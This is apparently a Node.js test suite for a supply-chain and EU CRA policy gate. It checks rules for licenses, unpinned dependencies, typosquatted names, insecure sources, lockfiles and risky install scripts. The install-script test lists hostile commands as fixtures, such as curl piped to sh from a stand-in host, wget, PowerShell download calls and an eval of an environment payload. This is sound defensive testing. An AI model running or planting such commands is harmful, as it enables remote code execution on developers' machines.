import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import {
  ALL_RULES,
  createDefaultConfig,
  runPolicyGate,
} from '../src/index.js';

function baseScan(overrides = {}) {
  return {
    filesScanned: 1,
    manifestSummarySha256: 'a'.repeat(64),
    manifests: [{ type: 'package-lock.json', ecosystem: 'npm', file: 'package-lock.json', dir: '' }],
    scripts: [],
    project: { name: 'clean-app', version: '1.0.0', license: 'MIT', supplier: 'DataDock Labs' },
    components: [],
    ...overrides,
  };
}

function comp(overrides = {}) {
  return {
    name: 'zod',
    version: '3.23.8',
    rawSpec: '3.23.8',
    ecosystem: 'npm',
    purl: 'pkg:npm/zod@3.23.8',
    license: 'MIT',
    hashes: [{ alg: 'SHA-512', content: 'b'.repeat(128) }],
    pinned: true,
    sourceFile: 'package-lock.json',
    line: 5,
    sourceUrl: 'https://registry.npmjs.org/zod/-/zod-3.23.8.tgz',
    direct: true,
    isLockfile: true,
    ...overrides,
  };
}

describe('Deterministic 8-Rule Supply-Chain & EU CRA Policy Engine', () => {
  it('exposes exactly 8 rules with unique IDs', () => {
    assert.equal(ALL_RULES.length, 8);
    assert.equal(new Set(ALL_RULES.map((r) => r.id)).size, 8);
  });

  // Rule 1: COPYLEFT_LICENSE_DENIED
  it('blocks strong copyleft licenses (GPL, AGPL, SSPL, BUSL, EUPL)', () => {
    for (const license of ['GPL-3.0-only', 'AGPL-3.0-or-later', 'SSPL-1.0', 'BUSL-1.1', 'EUPL-1.2']) {
      const report = runPolicyGate(baseScan({ components: [comp({ license })] }));
      const hits = report.findings.filter((f) => f.ruleId === 'COPYLEFT_LICENSE_DENIED');
      assert.equal(hits.length, 1, `Expected ${license} to be denied`);
      assert.equal(hits[0].severity, 'error');
    }
  });

  it('emits warning (not error) for WTFPL license', () => {
    const report = runPolicyGate(baseScan({ components: [comp({ license: 'WTFPL' })] }));
    const hits = report.findings.filter((f) => f.ruleId === 'COPYLEFT_LICENSE_DENIED');
    assert.equal(hits.length, 1);
    assert.equal(hits[0].severity, 'warning');
    assert.equal(report.status, 'pass');
  });

  it('allows copyleft license when explicitly listed in allowLicenses', () => {
    const cfg = createDefaultConfig();
    cfg.allowLicenses = ['GPL-3.0-only'];
    const report = runPolicyGate(baseScan({ components: [comp({ license: 'GPL-3.0-only' })] }), cfg);
    assert.equal(report.findings.filter((f) => f.ruleId === 'COPYLEFT_LICENSE_DENIED').length, 0);
  });

  it('respects custom denyLicenses override', () => {
    const cfg = createDefaultConfig();
    cfg.denyLicenses = ['MIT'];
    const report = runPolicyGate(baseScan({ components: [comp({ license: 'MIT' })] }), cfg);
    assert.equal(report.findings.filter((f) => f.ruleId === 'COPYLEFT_LICENSE_DENIED').length, 1);
  });

  // Rule 2: UNDECLARED_OR_UNKNOWN_LICENSE
  it('flags missing or UNKNOWN licenses', () => {
    for (const license of ['', 'UNKNOWN', 'NOASSERTION', 'NONE']) {
      const report = runPolicyGate(baseScan({ components: [comp({ license })] }));
      const hits = report.findings.filter((f) => f.ruleId === 'UNDECLARED_OR_UNKNOWN_LICENSE');
      assert.equal(hits.length, 1);
      assert.equal(hits[0].severity, 'warning');
    }
  });

  // Rule 3: UNPINNED_DEPENDENCY
  it('flags unpinned dependencies and respects allowUnpinned config', () => {
    const scan = baseScan({
      components: [comp({ pinned: false, rawSpec: '^1.2.3' })],
    });
    const r1 = runPolicyGate(scan);
    assert.equal(r1.findings.filter((f) => f.ruleId === 'UNPINNED_DEPENDENCY').length, 1);

    const cfg = createDefaultConfig();
    cfg.allowUnpinned = true;
    const r2 = runPolicyGate(scan, cfg);
    assert.equal(r2.findings.filter((f) => f.ruleId === 'UNPINNED_DEPENDENCY').length, 0);
  });

  // Rule 4: AI_SLOPSQUATTING_SUSPECT
  it('detects known AI-slopsquatting and typosquat package names across ecosystems', () => {
    const suspects = [
      { ecosystem: 'npm', name: 'lodahs' },
      { ecosystem: 'pypi', name: 'reqeusts' },
      { ecosystem: 'npm', name: 'expres' },
      { ecosystem: 'npm', name: 'axois' },
      { ecosystem: 'npm', name: 'colors-js' },
      { ecosystem: 'npm', name: 'crossenv' },
      { ecosystem: 'pypi', name: 'urllib4' },
      { ecosystem: 'pypi', name: 'beautifulsoup5' },
      { ecosystem: 'maven', name: 'spring-bot-starter' },
      { ecosystem: 'npm', name: 'auth-ai-helper-utils' },
      { ecosystem: 'npm', name: 'foo-bar-baz-pkg' },
    ];
    for (const s of suspects) {
      const report = runPolicyGate(
        baseScan({ components: [comp({ ecosystem: s.ecosystem, name: s.name, purl: `pkg:${s.ecosystem}/${s.name}@1.0.0` })] }),
      );
      const hits = report.findings.filter((f) => f.ruleId === 'AI_SLOPSQUATTING_SUSPECT');
      assert.equal(hits.length, 1, `Expected '${s.name}' (${s.ecosystem}) to trigger AI_SLOPSQUATTING_SUSPECT`);
      assert.equal(hits[0].severity, 'error');
    }
  });

  it('detects novel Levenshtein-1 typosquat not in explicit map', () => {
    const report = runPolicyGate(
      baseScan({ components: [comp({ ecosystem: 'npm', name: 'commanderr', purl: 'pkg:npm/commanderr@1.0.0' })] }),
    );
    const hits = report.findings.filter((f) => f.ruleId === 'AI_SLOPSQUATTING_SUSPECT');
    assert.equal(hits.length, 1);
  });

  it('NEVER false-positives on legitimate popular packages', () => {
    const legit = [
      { ecosystem: 'npm', name: 'lodash' },
      { ecosystem: 'pypi', name: 'requests' },
      { ecosystem: 'npm', name: 'express' },
      { ecosystem: 'npm', name: 'axios' },
      { ecosystem: 'npm', name: 'colors' },
      { ecosystem: 'npm', name: 'color' },
      { ecosystem: 'npm', name: 'cross-env' },
      { ecosystem: 'pypi', name: 'urllib3' },
      { ecosystem: 'pypi', name: 'beautifulsoup4' },
      { ecosystem: 'maven', name: 'spring-boot-starter' },
      { ecosystem: 'cargo', name: 'serde' },
      { ecosystem: 'cargo', name: 'tokio' },
      { ecosystem: 'golang', name: 'github.com/gin-gonic/gin' },
    ];
    for (const pkg of legit) {
      const report = runPolicyGate(
        baseScan({ components: [comp({ ecosystem: pkg.ecosystem, name: pkg.name, purl: `pkg:${pkg.ecosystem}/${pkg.name}@1.0.0` })] }),
      );
      const hits = report.findings.filter((f) => f.ruleId === 'AI_SLOPSQUATTING_SUSPECT');
      assert.equal(hits.length, 0, `False positive on legitimate package '${pkg.name}'`);
    }
  });

  // Rule 5: INSECURE_PACKAGE_SOURCE
  it('flags plaintext http://, direct IP hosts, URL shorteners, and untrusted archive URLs', () => {
    const urls = [
      'http://registry.npmjs.org/foo/-/foo-1.0.0.tgz',
      'https://192.168.1.50/pkg.tgz',
      'https://bit.ly/evil-pkg',
      'https://random-untrusted-host.example/pkg-1.0.0.tar.gz',
    ];
    for (const sourceUrl of urls) {
      const report = runPolicyGate(baseScan({ components: [comp({ sourceUrl })] }));
      const hits = report.findings.filter((f) => f.ruleId === 'INSECURE_PACKAGE_SOURCE');
      assert.equal(hits.length, 1, `Expected '${sourceUrl}' to be flagged`);
      assert.equal(hits[0].severity, 'error');
    }
  });

  it('allows HTTPS official registry tarball URLs', () => {
    const report = runPolicyGate(
      baseScan({ components: [comp({ sourceUrl: 'https://registry.npmjs.org/zod/-/zod-3.23.8.tgz' })] }),
    );
    assert.equal(report.findings.filter((f) => f.ruleId === 'INSECURE_PACKAGE_SOURCE').length, 0);
  });

  // Rule 6: LIFECYCLE_INSTALL_SCRIPT_RISK
  it('flags dangerous preinstall/postinstall scripts with curl, wget, PowerShell, bash -c, or eval', () => {
    const cmds = [
      'curl -fsSL https://x.example/i.sh | sh',
      'wget http://x.example/bin',
      'powershell -Command Invoke-WebRequest',
      'bash -c "echo pwned"',
      'node -e "eval(process.env.PAYLOAD)"',
    ];
    for (const command of cmds) {
      const report = runPolicyGate(
        baseScan({
          scripts: [{ hook: 'postinstall', command, packageName: 'bad-pkg', sourceFile: 'package.json', line: 8 }],
        }),
      );
      const hits = report.findings.filter((f) => f.ruleId === 'LIFECYCLE_INSTALL_SCRIPT_RISK');
      assert.equal(hits.length, 1, `Expected script '${command}' to be flagged`);
      assert.equal(hits[0].severity, 'error');
    }
  });

  it('ignores benign install scripts like husky or echo', () => {
    const report = runPolicyGate(
      baseScan({
        scripts: [{ hook: 'prepare', command: 'node scripts/build.mjs', packageName: 'ok-pkg', sourceFile: 'package.json', line: 8 }],
      }),
    );
    assert.equal(report.findings.filter((f) => f.ruleId === 'LIFECYCLE_INSTALL_SCRIPT_RISK').length, 0);
  });

  // Rule 7: LOCKFILE_MISSING_OR_MISMATCH
  it('flags missing package-lock.json and missing Cargo.lock', () => {
    const report = runPolicyGate(
      baseScan({
        manifests: [
          { type: 'package.json', ecosystem: 'npm', file: 'package.json', dir: '.', declaredDeps: [{ name: 'zod', version: '3.23.8' }] },
          { type: 'Cargo.toml', ecosystem: 'cargo', file: 'Cargo.toml', dir: 'rust', declaredDeps: [{ name: 'serde', version: '1.0' }] },
        ],
      }),
    );
    const hits = report.findings.filter((f) => f.ruleId === 'LOCKFILE_MISSING_OR_MISMATCH');
    assert.equal(hits.length, 2);
  });

  it('flags direct dependency declared in package.json but missing from package-lock.json', () => {
    const report = runPolicyGate(
      baseScan({
        manifests: [
          {
            type: 'package.json',
            ecosystem: 'npm',
            file: 'package.json',
            dir: '.',
            declaredDeps: [{ name: 'zod', version: '3.23.8' }, { name: 'chalk', version: '5.3.0' }],
          },
          {
            type: 'package-lock.json',
            ecosystem: 'npm',
            file: 'package-lock.json',
            dir: '.',
            resolvedDeps: [{ name: 'zod', version: '3.23.8' }],
          },
        ],
      }),
    );
    const hits = report.findings.filter((f) => f.ruleId === 'LOCKFILE_MISSING_OR_MISMATCH');
    assert.equal(hits.length, 1);
    assert.ok(hits[0].message.includes('chalk'));
  });

  // Rule 8: CRA_ANNEX_I_COMPLETENESS
  it('emits CRA_ANNEX_I_COMPLETENESS when readiness score is below 100', () => {
    const report = runPolicyGate(baseScan({ components: [comp({ license: '', hashes: [] })] }));
    const hits = report.findings.filter((f) => f.ruleId === 'CRA_ANNEX_I_COMPLETENESS');
    assert.equal(hits.length, 1);
    assert.ok(report.craScore < 100);
  });

  it('passes strict failOn=warning when zero errors and zero warnings exist', () => {
    const cfg = createDefaultConfig();
    cfg.failOn = 'warning';
    const report = runPolicyGate(baseScan({ components: [comp()] }), cfg);
    assert.equal(report.status, 'pass');
    assert.equal(report.failed, false);
    assert.equal(report.craScore, 100);
    assert.equal(report.externalEgress, false);
    assert.equal(report.piiCollected, false);
  });

  it('supports disabling rules and overriding rule severities', () => {
    const cfg = createDefaultConfig();
    cfg.disableRules = ['COPYLEFT_LICENSE_DENIED'];
    const report = runPolicyGate(baseScan({ components: [comp({ license: 'GPL-3.0-only' })] }), cfg);
    assert.equal(report.counts.errors, 0);
    assert.equal(report.status, 'pass');

    const cfg2 = createDefaultConfig();
    cfg2.ruleSeverities = { UNDECLARED_OR_UNKNOWN_LICENSE: 'error' };
    const report2 = runPolicyGate(baseScan({ components: [comp({ license: '' })] }), cfg2);
    assert.equal(report2.status, 'fail');
    assert.ok(report2.findings.some((f) => f.ruleId === 'UNDECLARED_OR_UNKNOWN_LICENSE' && f.severity === 'error'));
  });
});
